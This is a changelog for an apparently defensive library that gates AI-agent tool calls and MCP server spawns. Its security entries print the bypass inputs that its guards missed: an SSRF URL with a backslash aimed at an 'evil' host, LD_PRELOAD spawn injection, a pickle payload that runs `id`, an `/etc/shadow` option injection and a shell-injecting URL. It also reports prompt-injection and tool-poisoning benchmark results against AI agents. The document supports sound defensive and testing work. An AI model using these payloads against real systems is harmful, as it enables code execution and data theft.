  opt-in `reject_option_values` check (0.10.25 F16) never saw such a slot either. It is
  now refused with `ArgvNonStringSlotError`, a subclass of `ArgvStringConcatenationError`
  so every caller that already refuses on that refuses on this.
- **`McpSubprocessArgInjectionGuard.evaluate` allowed any config that was not a mapping**
  (a list, a string, `bytes`, a number) as "no spawn config to inspect". Only `None` means
  that; anything else that is not a mapping is now `DENY_UNINSPECTABLE`, a new verdict.
- **Five guards crashed instead of refusing an unexpected top-level shape.**
  `StdioMetaGuard.evaluate` raised `TypeError` on a non-string argv element and on an
  `args` that was not a sequence, `AttributeError` on a spec that was not a mapping, and
  dropped a `command` of any type other than `str` / `list`, so argv[0] was never the
  program; `StdioCommandInjectionGuard.evaluate` and `ConfigPathGuard.evaluate` raised
  `AttributeError` on a payload that was not a mapping; `LoopbackSessionSpawnGuard
  .check_spawn` raised `TypeError` on a number and `str()`-coerced a non-string element;
  `McpConfigPinSet.check` raised `ValueError` on an `args` that contained itself and
  `TypeError` on a config that was not a mapping. Each now returns its own refusal
  (`non_string_argv` / `unreadable_shape` findings, `DENY_UNINSPECTABLE`,
  `McpConfigPinViolation(reason="unreadable")`): a crash is not a verdict, and a caller of
  `evaluate_or_raise` expects the guard's own error.
- **A bare `~` or `..` as a top-level argument never reached the filesystem gate.**
  `_looks_like_path` read a path-named key, a leading separator, a drive prefix, a
  separator anywhere or a file extension, but not the home-relative or traversing shape
  the nested walk already read, so `read(label="~")` under a parameter not named like a
  path ran unchecked while `read(labels=["~"])` was refused. The top-level test now shares
  `_is_absolute_or_escaping` with the nested one.
- **`@requires` placed above `@Airlock` enforced nothing.** It set its attribute on the
  wrapper `@Airlock` returned, but the capability gate read the undecorated tool, so the
  requirement was never checked and the tool ran. The gate now reads the wrapper and the
  `__wrapped__` chain beneath it, and `get_required_capabilities` combines every
  requirement it finds along the chain instead of returning the first.

### Fixed

- A run marked with `with AirlockContext(session_id=...)` and no agent id gave its calls
  no session id (the ambient context was inherited only together with an agent id), so the
  per-run amplification ledger and the session-keyed guards folded every such run into one
  anonymous key, refusing a fresh run for another run's calls. The session, workspace and
  user ids now follow the rule `_run_context` applies: taken whenever the call lacks them,
  unless the ambient context names a different agent. Identity (agent id, roles) still
  needs an ambient agent id.
- The endpoint gate's refusal of an argument it could not read said `Endpoint blocked:
  unknown` and hinted about a URL that was never found; it now names the argument and the
  reason (nested too deeply, contains itself) like the filesystem and deserialization gates.

### Added

- `ArgvNonStringSlotError`; `McpSubprocessArgVerdict.DENY_UNINSPECTABLE`;
  `LoopbackSpawnVerdict.DENY_UNINSPECTABLE`.
- `scripts/check_bare_imports.py`, run by the `bare-install` job: imports every module
  under the package in the Pydantic-only venv. The job's import line loaded about three
  fifths of the package; `sequence_guard`, `action_contradiction_gate`, all of `cli/`, most
  of `integrations/` and several `mcp_spec` modules are imported lazily or by nothing, so a
  module-level extra import in one of them passed CI.
- `tests/test_adaptive_redteam_registry_parity.py`: every `mcp_spec/*guard*.py` module must
  be a red-team bypass target; the registry was a hand-kept tuple nothing checked against
  the directory.

### CI

- The `test` job installs `[crypto]` and asserts `cryptography` imports.
  `tests/test_identity.py` and `tests/test_attested_admission.py` importorskip it, and it
  arrived only transitively, through `mcp`'s `pyjwt[crypto]` and FastMCP's `authlib`: a
  release of either that dropped the dependency would have turned the Ed25519 identity and
  attested-admission suites into silent skips.

### Docs

- `CLAUDE.md` files re-audited against the tree, one read-only pass per section: the
  sandbox backend sentence (`get_default_backend()` never returns Modal), the adapter list
  (the README's gated twelve plus two user-invoked gates), the five snippet-included
  results files, the `deep` Hypothesis profile (wired to nothing), `from_toml_if_exists`,
  the four `ContextExtractor.CONTEXT_ATTRS` names, UP035 among the rules that fire at
  `py311`, the two post-v0.5.1 bare-`Exception` classes, the branch-prefix vocabulary in
  use, `Capability` as the one `Flag`, `credential_scopes` as the one carrier field,
  the superseded pricing snapshots; `integrations/CLAUDE.md` gains the Managed Agents gate,
  the Messages schema contract, the task-budget wire shape and the deprecation rule;
  `mcp_spec/CLAUDE.md` the 0.10.25 and 0.10.26 shape fixes and the red-team registry
  step; `benchmarks/CLAUDE.md` the `mcptox/` and `fix_hints/` harnesses and the corrected
  `--write` / checkpoint semantics; `tests/cves/CLAUDE.md` the filename rule of the watcher.
  AGENTS.md's branch-naming line matches the history.

### CVE triage

- **CVE-2026-57496** (NetLicensing MCP `product_number` path traversal, #329): in scope;
  `SafePathValidator` refuses the traversal segment as a second defence, the `..%2F`
  slash-encoded form included, and a fully percent-encoded segment passes on purpose: a
  filesystem-path validator does not URL-decode. The complete fix is upstream in 0.1.8. A
  second-defence fixture that pins where it stops (#346).
- **CVE-2026-108953** (mac-shell-mcp `execute_command` metacharacters, #317): in scope;
  `StdioCommandInjectionGuard` refuses the metacharacter form as a second defence, and a
  bare `$VAR` passes on purpose. The complete fix is upstream in 2.0.0. A second-defence
  fixture that pins where it stops (#346).
- The catalog counts 57 regression modules and 57 distinct CVEs (49 with a row of their
  own, 8 in umbrella modules) (#346).

## [0.10.25] - 2026-10-17

### Security

- **`~` in a path was never expanded, so the filesystem gate checked the wrong string.**
  `~/.ssh/id_rsa` resolved to `$CWD/~/.ssh/id_rsa`; if the working directory sat inside an
  allowed root and the tool itself expanded `~`, the real read passed the gate. A path that
  starts with `~` is now required to pass the roots and deny patterns in **both** its literal
  and its `expanduser` form, and a nested `~user/...` value is path-checked by its shape.
- **Path and policy refusals disclosed the negative space.** A filesystem refusal quoted the
  matching deny glob and a value's `symlink_location`; a policy refusal quoted the deny
  pattern. The model only needs the positive space (allowed roots, allowed endpoints), so the
  deny pattern, glob and symlink location are stripped from model-visible `fix_hints` and
  metadata.
- **A deserialization refusal named the detector that matched**, handing a probing caller the
  signature that tripped it. The refusal now withholds the matched detector.
- **Managed Agents tool calls were audited, never gated.** `audit_managed_agent_invocation`
  only logged, and `DEFAULT_HARNESS_TOOLS` named tools the real toolset does not have
  (`read_file`, `web_browse`, `code_execute`), so the real `always_allow` toolset was never
  reviewed. A new `ManagedAgentToolGate.review()` runs kill switch → tool-known → allowlist →
  per-tool input checks (lexical POSIX path policy, glob/grep prefix, `web_fetch`
  `validate_endpoint`, `bash` command check) → `policy.check`, any error denying, and returns
  a `user.tool_confirmation` whose `deny_message` is the refusal text. `build_agent_toolset()`
  puts every enabled tool under `always_ask`; `check_agent_toolset()` flags any `auto` /
  `always_allow` tool that would bypass the gate. Scope is stated honestly: path checks are
  lexical, `bash` is not parsed, a call the server allows on its own cannot be stopped, and
  the `deny_message` is visible to the model.
- **Adaptive red-team wave 1–3 fail-opens** (campaign against the project's own guards; each
  confirmed against ground truth or a careful read, each with a regression test):
  - **F1** `deserialization_guard` admitted a protocol-0 (text) pickle behind leading
    whitespace. Refused as `DENY_TEXT_PICKLE`.
  - **F2** backslash / control-character authority parser-differential SSRF (`http://host\@evil`):
    the authority span is now rejected when it carries `\`, TAB, CR or LF (`malformed_authority`).
  - **F3** `ssrf_egress_guard` admitted IETF-reserved / unallocated IP space (IPv6 `200::/7`…
    `fe00::/9`, IPv4 `240/4`) — no `is_reserved` catch. Now `DENY_RESERVED`.
  - **F4** `eval_rce_guard` admitted an eval-family call on a non-identifier receiver
    (`get_evaluator().eval(`, a leading `.eval(`): the sink regex excluded `.` from its left
    boundary. Aligned to a `\b` word boundary.
  - **F5** `config_path_guard` did not `expanduser` a `~` in `command` / `args` / `env`.
  - **F6** `stdio_meta_guard` never inspected `env`, so `env={"LD_PRELOAD": …}` (DYLD_*,
    BASH_ENV, NODE_OPTIONS, …) reached spawn — RCE. `env` is now inspected.
  - **F8** `subprocess_arg_guard`'s dangerous-env denylist missed LD_AUDIT, GCONV_PATH,
    RUBYLIB, PERL5OPT, CLASSPATH, JAVA_TOOL_OPTIONS, PYTHONHOME, DYLD_FALLBACK_* and more.
  - **F9** `stdio_guard` let a joined `-cCODE` defeat the `^-c$` deny (Python reads `-cXXX`
    as `-c XXX`) — inline RCE even under the shipped OX preset. Deny widened to `^-[A-Za-z]*c`
    / `^-[A-Za-z]*m`.
  - **F10** relative `argv[0]` was matched by basename only; `../python` / `evil/python`
    (a planted binary) is now refused (`relative_path_binary`).
  - **F11** `stdio_guard` passed U+2028/U+2029 line terminators and directional marks
    (LRM/RLM/ALM) the Trojan-Source model claims to catch. Added to the banned set.
  - **F12** `stdio_command_injection_guard` omitted a single `&`, `<`/`>` redirection and
    `<(` / `>(` process substitution from its metachars.
  - **F13** `loopback_spawn_guard` latched a wrapper's value-taking option onto the wrong
    program (`env -u python bash` → execs `bash`); the option's argument is now skipped.
  - **F15** `filter_eval_rce_guard` missed lambda default args / positional-only `/`
    (CVE-2026-25592 class), C# `Expression . Lambda` whitespace, and Razor `@(eval(…))`.
  - **F16** `argv_guard` admitted single-token option injection (`--kubeconfig=/etc/shadow`):
    new opt-in `reject_option_values` + `ArgvOptionInjectionError` (default off, no behaviour
    change).
  - **F18** `bind_address_guard` admitted every kernel-lenient spelling of `0.0.0.0`
    (`0`, `0x0`, `00.00.00.00`, `000.000.000.000`, `0x0.0x0.0x0.0x0`, `0.0.0`, `0.00.0.0`):
    `_is_public_bind` checked only a literal set + strict `ipaddress`. Now also refuses
    anything `socket.inet_aton` maps to `0.0.0.0` (CVE-2026-23744 class), with no false
    positives on real addresses.

### Changed

- **Task-budget wire shape.** `build_task_budget(total, remaining=None)` now returns
  `{"type": "tokens", "total": N[, "remaining": M]}` (20,000-token minimum,
  `InvalidTaskBudgetError`), wrapped by `build_output_config` as
  `{"output_config": {"task_budget": …}}`. `CostTracker.to_task_budget` and the SDK kit
  delegate to it. The old body shape is rejected.
- **Messages adapter tool schema** is derived from resolved type hints, so a tool's
  parameters carry real `integer` / `number` / `boolean` types, `anyOf`, `enum`, `$defs` and
  constraints instead of every field being `"string"`; an unresolvable annotation raises at
  registration. A refusal now returns `is_error: true` with the refusal text; an unknown tool
  and a coroutine result also return `is_error`.
- **`DEFAULT_HARNESS_TOOLS`** is corrected to alias the real eight-tool `AGENT_TOOLSET_TOOLS`.

### Deprecated

Each still works, now warns (`FutureWarning`, removal in v1.0.0):

- Agent SDK adapter `managed_audit` and `auto_memory_policy` — nothing ever read them.
- Messages adapter `auto_process_tools` — nothing ever applied it.
- Managed Agents `audit_managed_agent_invocation` — superseded by `ManagedAgentToolGate`.

### Added

- `self_heal.is_refusal()` / `refusal_text()` — the error plus "Fix hints:" lines, never the
  metadata; the Claude Agent SDK adapter's error result delegates to them byte-for-byte.
- Actionable `fix_hints` across the refusal families (missing / unexpected / repeated
  arguments, literal and enum values, numeric bounds, length and pattern constraints, path
  refusals naming the allowed roots), and `handle_capability_denied` wired into
  `core._check_capabilities`, which returned no hints before.
- `build_task_budget` / `build_output_config` (see Changed).
- `build_agent_toolset` / `check_agent_toolset` / `ManagedAgentToolGate` / `RemotePathPolicy`
  / `AGENT_TOOLSET_TOOLS` (see Security).
- Async `aprocess_tool_use` / `aprocess_message_tools` on the Messages adapter.
- Live API contract tests under `tests/live/` (`AIRLOCK_LIVE=1` + a key), a `make test-live`
  target, `--ignore=tests/live` in the default run, and a third "live API contract tests"
  bucket in the test-count badge.

### Fixed

- The CrewAI adapter wrapped each tool twice under some entry points; it now wraps exactly
  once.
- `@requires` kept an async tool async when a capability is denied (it could return a
  non-awaitable).
- The link and docs-API claim gates skip agent worktrees and smoke venvs.

### Benchmarks

Offline, deterministic results (no API, no paid calls):

- **Adaptive red-team** (`benchmarks/adaptive_redteam/`): a no-LLM-judge campaign against the
  project's own 38 bypass-target guards. Waves 1–3 ran at seed 0; wave 1's value gates scored
  0/491 oracle-confirmed bypasses, wave 3 a clean control baseline across all 27 lower-surface
  guards. Findings F1–F18 are in Security above; the harness's own over-report (F17) and a
  crash on a method-style `fix_hints` were fixed. Nulls ship as nulls with denominators; the
  full multi-seed campaign continues after the merge.
- **AgentDojo** deterministic bound + the 949-pair census, and the replay of AgentDojo's
  published Claude 3.x runs (the per-task least-privilege policy refuses an injection-target
  call in 433/532 successful attacks).
- **scan-tools** over the real MCPTox corpus (1,338 unique poisoned descriptions, 362 clean
  tools).
- Harness-injection cells now scrub the session env (`ANTHROPIC_*`, `CLAUDE_CODE_*`, …) and
  record the auth method and observed models per cell.

Credit-funded Claude 5.x passes (priced by exact model id; $43 total against a $180 hard cap;
every denominator, API-refusal category and interval is in the per-harness `RESULTS.md`; raw
outputs stay in `~/.cache/agent-airlock-bench/`, never vendored):

- **Tool poisoning — MCPTox v2 (1,348 cases), fresh two-arm run** on Haiku 5.5, Sonnet 5.5
  and Opus 5.5 (plus a 200-case Fable 5.1 subset), poisoned (P) vs clean (C), judge-free.
  Under the G (tool allowlist) and LP (least-privilege) tiers every direct poisoned-tool call
  is refused (Haiku 74/74, Sonnet 42/42, Opus 26/26), at a clean-call false-refusal cost of
  0–1.8% (G) and 4.2–6.2% (LP); G0 (contract only) admits them by design. Poisoned-prompt API
  refusal rises with capability (Haiku 0%, Sonnet 12.7%, Opus 24.1%) and direct execution
  falls (5.5% → 3.6% → 2.5%); influence over Templates 2+3 is ~40–55%. Residual: LP still
  admits 93–98% of poison-literal calls (it scopes resources, not argument content).
- **Indirect prompt injection — AgentDojo, Claude 5.5 model-in-the-loop** (Haiku and Sonnet,
  168 pairs/arm, all 4 suites, `tool_knowledge`). An honest near-null: the models resist this
  fixed-template attack unaided (undefended ASR 5–8%), so airlock's realised reduction is
  +0–1% at a +14% benign-refusal cost; the 86% deterministic bound (the per-task policy would
  refuse the injection-target call) is the informative measure against capable models.
- **fix_hints recovery — Claude 5.5, R1 (pre-B5 hints) vs R2 (B5 hints)** over 500 synthetic
  refusal scenarios, arms H (full payload) / N (no hints) / S (SDK refusal text). Capable
  models recover ~95–98% of refusals from the error alone, so hints give a small overall
  uplift, concentrated where the positive space is actionable (path-outside-roots, scope
  unstated: H 83% vs N 67% vs S 50%); the full payload beats the terse SDK text significantly
  on changed scenarios (p < 0.001). Docs-only; no README row.
- **Framework smoke matrix — Haiku 5.5** (`docs/COMPATIBILITY.md`): one allowed + one denied
  tool call through each framework's airlock integration; 10/11 PASS, AutoGen ERROR (it sends
  `temperature=1.0`, needs `anthropic<1`, then hits an autogen-side HTTP 400).

### Corrected public claims

- The "45% → 10%" block-rate figure is relabeled as the 2026-07-31 gpt-4o-mini pass (the
  2026-08-08 pass measured 42→12 and 72→22); the AgentDojo row is retitled "Indirect prompt
  injection · AgentDojo" (the attack was always a fixed template, not adaptive); codex
  finished 72/72, not 52/72; the "609" set is described as the tool-call-target subset of 949;
  MCPTox citations move to v2 (1,348 cases). Each was fixed in every hand-synced copy.

## [0.10.24] - 2026-10-10

### Security

- **The gates that read argument values read only some of them.** The deserialization
  guard (step 2.7), the filesystem check (step 3) and the endpoint check (step 5) looked at
  keyword arguments only, and only at top-level `str` (or `bytes`) values. A positional
  argument, a list of paths, a path inside a mapping, a `pathlib.Path`, a pydantic `AnyUrl`
  or `urllib.parse` result, and a pickle inside a list all walked past them, and the real
  tool ran: `read_file(SECRET)` returned the file that `read_file(path=SECRET)` was refused.
  The three gates now read every argument the call passes, positional ones by their
  parameter name (`agent_airlock._arg_walk`): down through mappings (keys included),
  sequences, sets and mapping views, and into pydantic models and dataclasses the tool's
  author defined, since FastMCP, PydanticAI and the OpenAI Agents SDK hand a model-typed
  tool an instance. The run wrapper the call's context came from, and objects from agent
  frameworks, are not walked. Input nested deeper than 32 levels, or a container that
  contains itself, is refused rather than skipped. A URL is now any `scheme://`, in any
  case, after leading whitespace (`HTTP://` and ` http://` walked past the endpoint
  check), a `file:` URI is checked as a path, and a NUL byte in a path is refused instead
  of escaping as a raw `ValueError`. `UnsafeDeserializationGuard` reads nested values
  when called directly too.

- **`BlockStrategy.HONEYPOT` turned the filesystem check off.** Its branch in step 3 was a
  bare `pass`, so a path outside the allowed roots ran the real tool and returned the real
  file instead of the honeypot's fake one. A violation is now refused under the honeypot
  strategy too, and the wrapper answers with the honeypot data, as the docs always said.
  A honeypot reply also wrote no audit record; it now writes `blocked: true` with
  `honeypot: true`.

- **A policy resolver that returned `None` ran the call with no policy at all**, so a
  tenant or workspace the resolver did not know was allowed everything. It now refuses
  the call. Return `PERMISSIVE_POLICY` to allow a call on purpose.

- **One kill-switch key could release a freeze meant to need a quorum.** The listener
  accepted any configured signer's MAC and then counted the envelope's self-declared
  `keyid` as the vote, so one key signing two resets under two names met the 2-of-3
  quorum. A vote now counts under the signer whose key verified it.

- **Replayed kill-switch resets released a new freeze, with no key.** `ts_epoch` was
  signed but never compared, so resets captured from an earlier incident and re-published
  to the stream disarmed the next freeze. A broadcast whose signature the listener has
  already seen is now a replay and is ignored; a reset counts only while frozen and only
  when it is ordered after the freeze's threshold, the highest stamp the listener had
  applied when the freeze began; a distinct trigger always freezes; and every stamp is
  ordered no later than the listener's own clock plus `max_clock_skew_seconds` (300 s).
  No sender's clock, fast or slow, can make a freeze unresettable or a trigger ignored.

- **A malformed kill-switch frame could swallow a real trigger.** A frame `poll()` could
  not read (`"version": null`, a list `ts_epoch`, a non-ASCII signature) raised out of the
  loop after the transport had handed over the whole batch, so a trigger queued behind it
  was lost and the fleet never froze. Each frame is now read on its own; the signature
  must be 64 hex characters and `ts_epoch` finite.

- **The per-model-tier budget priced every model at the `"default"` (Sonnet) row**,
  whatever `model_id` the call carried, so a dearer model's call passed a cap it breaches:
  `claude-opus-4-7` with 100k input tokens is 60¢ worst case against the strict preset's
  50¢ frontier cap, and was allowed at 36¢. The worst case is now priced at `model_id`'s
  own row (a dated snapshot, `<key>-YYYYMMDD`, at its model's), and an unlisted model at
  the table's dearest row. Reconciliation prices the same way. The price table now lists
  the current lineup, so `claude-fable-5-1`, `claude-opus-5-5`, `claude-sonnet-5-5` and
  `claude-haiku-5-5` price at their own rows rather than the dearest.

- **`AgentSDKCreditBudget` defaulted to the superseded 2026-06 price snapshot**, which its
  own module called stale: a $10 pool allowed a second 1M-in/1M-out Haiku 4.5 call at a
  counted $9.60 when the real spend is $12.00, and every Claude 5 model raised
  `ValueError`. It now defaults to the current snapshot, `anthropic_pricing_2026_10.json`,
  read from the official pricing page on 2026-10-10: it adds the Claude 5.5 / 5.1 lineup
  to the September card, whose rates are all unchanged.

- **Six MCP guards let through shapes they could not read**, the class 0.10.21 closed in
  the two spawn guards. `ConfigPathGuard` allowed a list `command`, a string `args`, and a
  list or `MappingProxyType` `env`; `McpConfigPinSet` admitted `LD_PRELOAD` when `env` was
  a list or a string; `EvalRCEGuard` and `FilterEvalRCEGuard` allowed payloads inside a
  list or a nested mapping; `StdioCommandInjectionGuard` skipped non-string argv items;
  `MCPServerEnvInterpolationGuard` skipped bytes, sets and a non-mapping config. Each now
  reads every shape or refuses it.

- **A tenant-scoped Claude auto-memory path could reach another tenant.**
  `guarded_read` / `guarded_write` checked the path with a bare prefix test, so
  `/memory/<tenant>/../<other>/notes.md` passed. A `..` segment (`/` or `\` separated) or
  a NUL is now refused.

- **`UnsafeDeserializationGuard` missed every pickle without 0x80 magic.** A protocol 0
  (text) pickle, including the classic `cos\nsystem\n(S'id'\ntR.` payload, and any
  protocol 0/1 pickle that names a callable passed as a string or bytes argument. They are
  refused as `DENY_TEXT_PICKLE`. A data-only protocol-1 pickle is binary and still passes;
  it can only build plain containers. The guard also reads its transport-declaration
  argument for content now, instead of skipping it.

### Changed

- **The value-reading gates can refuse calls that used to pass:** a path or URL passed
  positionally, nested in a container or model, or as a mapping key is now checked. A
  top-level argument keeps the old path test. A nested string is a path only by its shape
  (absolute, `~`, `..`) or under a path-named key with a separator or file extension, so
  `application/json` in a headers mapping or a bare word under `source` is not; bytes are
  a path only under a path-named key and only when shaped like one, so an upload's content
  under `file=` is not. `PATH_PARAM_NAMES` gains the plurals (`paths`, `files`, ...), and
  `URL_PARAM_NAMES` gains `urls`, `uris`, `endpoints`, `links` and `hrefs`.
- **A policy resolver that returns `None` refuses the call** (see Security).
- **Kill switch:** a listener needs at least `reset_quorum_threshold` signers to be
  resettable (installing one with fewer logs `kill_switch_reset_unreachable`); duplicate
  keyids or a shared key among signers raise `QuorumError`; `KillSwitchListener` gains
  `max_clock_skew_seconds` (default 300) and an injectable `clock`; a trigger is never
  dropped for its stamp, and a broadcast whose signature was already seen is ignored; a
  stamp beyond the allowance delays the next reset by at most the allowance; a listener
  started with `replay_history=False` can be refrozen by a replayed old trigger
  (fail-closed); a trigger whose `keyid` names another signer still freezes and is logged;
  `poll()` returns the number of broadcasts applied.
- **Tier budgets:** an unlisted `model_id` is priced at the pricing table's dearest row,
  which in `DEFAULT_PRICING` is `claude-3-opus`. Tag calls with the table's key, or add the
  model with `CostTracker(pricing=...)`; the refusal says which row it used (`priced_as`)
  and how to fix it. `BudgetEstimate`, `ReconciliationRecord` and `AirlockBudgetExceeded`
  gain `priced_as`. `DEFAULT_PRICING` gains `claude-opus-4-8`, `-4-6`, `-4-5` and
  `claude-sonnet-4-5`, so `CostTracker(model=...)` prices those at their own rows.
- **`AgentSDKCreditBudget` counts differently by default:** Haiku 4.5 a quarter higher,
  Opus 4.6 and 4.7 a third of before, and Claude 5 models are priced instead of raising.
  `override_pricing=load_anthropic_pricing_2026_06()` reproduces the old table.
- **New verdict members:** `DENY_TEXT_PICKLE` on `UnsafeDeserializationVerdict`, and
  `DENY_UNINSPECTABLE` on `UnsafeDeserializationVerdict`,
  `EvalRCEVerdict`, `FilterEvalRCEVerdict`, `StdioCommandInjectionVerdict` and
  `MCPEnvInterpolationVerdict`. `McpConfigPinViolation` gains `reason="unreadable"` and a
  `detail`; `McpConfigPinSet.from_manifest` raises `ValueError` on an unreadable entry; a
  list `env` now pins its keys, so a fingerprint stored from one under 0.10.23 mismatches
  (fail-closed).
- **Audit records** gain an optional `honeypot` field, written only when true.

### Fixed

- **`airlock egress-bench` never worked from the CLI.** In a checkout it raised
  `AttributeError` (the walker loaded into an unregistered module), and from an installed
  wheel `FileNotFoundError` (neither `scripts/egress_bench.py` nor the fixtures ship). It
  now runs in a checkout, exits 2 with a reason elsewhere, and exits 2 on an invalid
  fixture instead of a traceback; `make egress-bench` was never affected.
- **The docker CI job's `grep -q "5 passed"`** also matched `15 passed` and
  `5 passed, 1 skipped`. It now matches pytest's summary line, anchored, over only the
  files that hold docker-marked tests: collecting all of `tests/` added three
  collection-time skips of unrelated modules, which the loose grep had been hiding.
- **Three benchmark harnesses stamped the local date** (`blockrate`, `toolprivbench`,
  `harness_injection`) while the freshness gate reads the UTC day; they stamp UTC.
- **The blockrate sandbox arm could report a backend "ran" when nothing executed**, and it
  pinged a local Docker daemon, which `@Airlock(sandbox=True)` never dispatches to. It
  reports a backend only when admitted calls returned from it, in `RESULTS.md` and on
  the console; E2B is the only target.
- **`agentdojo --force`'s help said it replaces a dated block.** It appends one; dated
  blocks are never edited.
- **The README implied `@Airlock(sandbox=True)` could run on Docker, Modal or local
  backends.** It dispatches only to E2B; the others in `sandbox_backend.py` are called
  directly. The sandbox docs already said so. The README row now does too, and the
  concepts diagram no longer puts those backends or the circuit breaker on the decorator's
  path.
- **Stale comments:** the `py310` ruff-target note now names UP017, a safe fix that
  `make format` would apply unasked at `py311`; the reconciliation comment no longer says a
  session cap is fed by it; the pricing table no longer says an unknown model is
  over-estimated.

### Benchmarks

- **Every dated row was re-measured, not re-dated (#277, #278).** ToolPrivBench, the
  AgentDojo deterministic bound (524/609) and MCP conformance reproduced exactly against
  0.10.23; the conformance headline said 20/20 since 2026-08-10 and is corrected to 22/22,
  with the old figure kept on record. The gateway head-to-head is unchanged (airlock 12/12,
  Docker MCP Gateway 0/12). The harness-injection re-run is 0/36 on both arms for both
  harnesses, and the control did not fire, so it remains a null result. The OWASP Agentic
  matrix was re-verified, not restamped. All dates are UTC.
- **The freshness gate pairs each README row with its own landing-page row** by title,
  rather than checking the date against the whole page.
- **Harness injection:** `--model HARNESS=MODEL` pins a CLI's model, recorded per cell; a
  CLI that exits non-zero before doing anything is an `error` cell, not a zero, and a
  resumed checkpoint re-runs error cells and cells recorded under another model.

### CVE triage

- **CVE-2026-55176** (Soft Machine, #284): out of scope, a cross-tenant authorization bug
  in the service; a row in the out-of-scope table (#286).
- **CVE-2026-105697 and CVE-2026-105740** (Langflow stdio spawn, #287, #288): the
  authorization half is Langflow's; the spawn primitive is already refused by
  `McpSubprocessArgInjectionGuard`. Two second-defence fixtures (#289).
- **CVE-2026-105793 and CVE-2026-105788** (Microsoft UFO mobile adb, #290, #293): the
  reparsing shell is the callee's quoting; strict typing refuses the separators when the
  tool declares a narrow type. Two second-defence fixtures (#298) and the strict-typing
  note in `tests/cves/CLAUDE.md` (#299).
- **CVE-2026-105797** (SimpleChat stdio plugin, #296): the authorization ordering is the
  callee's; the stored spawn primitive is refused by `McpSubprocessArgInjectionGuard` with
  or without the `type` field. A second-defence fixture (#301).
- **CVE-2026-104120** (mcp-server-fetch `fetch_url` SSRF, #302): in scope; `SSRFEgressGuard`
  already refuses the destinations. A second-defence fixture (#306).
- **CVE-2026-108263** (Astron code node, #311): out of scope with no test, because a
  no-sandbox executor needs no eval-family call and a fixture would over-claim (#312).
- The catalog counts 55 regression modules and 55 distinct CVEs (47 with a row of their
  own, 8 in umbrella modules); a `test_cve_*.py` module is one catalog CVE (#291).

## [0.10.23] - 2026-10-03

### Security

- **`reauth_on_untrusted_reinvocation` never fired through `@Airlock`.** `ContextExtractor`
  builds a new `AirlockContext` for every call and copied only the caller's identity onto
  it, so the untrusted-output count went to an object the next call never saw, and an
  `authorize_once` grant made on the run's context was never read. A tool called again
  after its output had flowed back into the model ran without re-authorization, with a
  static policy or a resolver. `CAMOUFLAGE_RESISTANT_POLICY` and the CVE-2026-21520 and
  CVE-2026-75130 presets turn this guard on. A call's context now shares the run's count
  and grants: an `AirlockContext` its first argument carries, else the one set around it.

- **The action-contradiction gate missed a signal set on the run's context.** It read its
  `signal_field_key` from the per-call context, so a signal set with
  `with AirlockContext(metadata=...)` never tripped it and the privileged call ran. It read
  the `authorize_once` grant from there too, so a tripped gate could never be re-opened.
  A call's context now carries the run's metadata under its own, the precedence
  `_call_metadata` already used, and the run's grants.

- **A policy resolver skipped two post-call steps.** Marking untrusted output and
  reconciling the tier budget read `self.policy`, so they ran only for a static
  `SecurityPolicy`. Both now use the policy the call was checked against.

### Changed

- **A policy with `reauth_on_untrusted_reinvocation` refuses a call that belongs to no
  run**, rather than letting it through uncounted. Make the agent's calls inside
  `with AirlockContext(agent_id=...)`, or pass an `AirlockContext` as the run wrapper's
  `context`; the refusal says which. A surrounding context that names a different agent
  than the call does is not borrowed.

- **A call's context carries the surrounding context's metadata.** A policy resolver and
  `get_current_context()` inside a tool now see keys set with
  `with AirlockContext(metadata=...)`; where the call's own context sets the same key, the
  call's value wins.

### Fixed

- **The `sandbox=True` arm's published 204/204 parity was vacuous.** `@Airlock` takes the
  tool's name from the function it wraps, and the policy leg's stub was named `invoke`,
  which no allow-list names, so both dispatch paths refused all 200 policy items, the 100
  the allow-list admits included. The stub now carries each item's tool name and the leg
  compares policy refusals only. Re-run 2026-10-03: 204/204 agree, with 100 policy items
  admitted and 100 refused on both paths. The wrong figure stays in `RESULTS.md` beside the
  correction. Where `[sandbox]` and `E2B_API_KEY` are present, the arm now sends those 100
  admitted items to E2B as well as its 4 contract probes. The same run re-measured the headline: 100% blocked, 0% false-positive, p50
  0.0017 ms (0.0020 ms on 2026-09-16).

- **Eight CVEs the suite replays were not in the catalog**, while the marketplace said the
  umbrella modules' CVEs were "already listed". CVE-2026-26015, -30617, -30618, -30623,
  -30624, -30625 and -33224 (the OX supply-chain module) and CVE-2026-44717 (the Metis
  corpus) are now in a generated umbrella section, each linked to the NVD URL its sources
  carry. The README counts the 49 distinct CVEs the suite replays, 41 with a row of their
  own and 8 in that section, and the marketplace's "the other N" is gated.

- **The marketplace said the CVE suite works air-gapped.** Three allow-path tests resolve
  real public hosts and fail offline, because the SSRF guards refuse a host they cannot
  resolve. It says so now.

- **The demo quoted ~1.5µs per decision**, faster than any measured run. It quotes the
  measured p50, ~2µs.

- **Stale comments and docstrings:** the `_pre_execution` step list, the docker-test and
  suite counts in `ci.yml` and what its `test` job installs, the Makefile's note on
  `check_links.py`, the archived-servers preset's "shipped fixture", an opentelemetry
  "extra" that does not exist, and the `mcp_spec` package's list of 2026-07-28 guards.

## [0.10.22] - 2026-10-02

### Security

- **`SafeURL` checked where a URL points, never what it carries.** It refused a bad scheme,
  a metadata host and a private address, so `https://example.com/";id;#` passed. A tool
  that hands its URL to a shell inside double quotes runs that, as pi-llm-wiki did
  (CVE-2026-102911). `SafeURL` and `SafeURLAllowHttp` now refuse a URL carrying a character
  RFC 3986 requires to be percent-encoded (a control character, a space, `"`, `<`, `>`,
  `\`, `^`, a backtick, `{`, `|`, `}`) and the shell command substitution `$(`, which is
  legal URL syntax but which no URL needs unencoded. The same check stops a `\r\n` header
  injection riding in a URL. `$name` is still allowed, because real URLs use it (OData's
  `$select`), so inside double quotes a URL can still expand an environment variable: the
  complete fix is not building shell strings.

### Changed

- **A raw space in a URL is now refused.** `https://example.com/my file.pdf` was never a
  valid URL; percent-encode it (`%20`). The refusal names the characters to encode, so a
  model can retry with a fixed URL. Non-ASCII text is left alone, so internationalized URLs
  still pass.

- **CVE-2026-102911 (#256) is closed**, a month ahead of its deferral date. Its four strict
  `xfail` cases are plain assertions now, and its catalog fit is Partial, for the `$name`
  limit above.

### Removed

- **`uv.lock`.** It was committed on 2026-01-31 and never updated (it still named version
  0.1.0), and nothing read it: CI, the Makefile and the Dockerfile install with pip. It is
  gitignored now, so `uv run` keeps its lockfile local.

## [0.10.21] - 2026-10-02

### Security

- **`McpSubprocessArgInjectionGuard` let through spawn configs it could not read.** It took
  the program only from a string `command` or `cmd`, or from the first element of a list
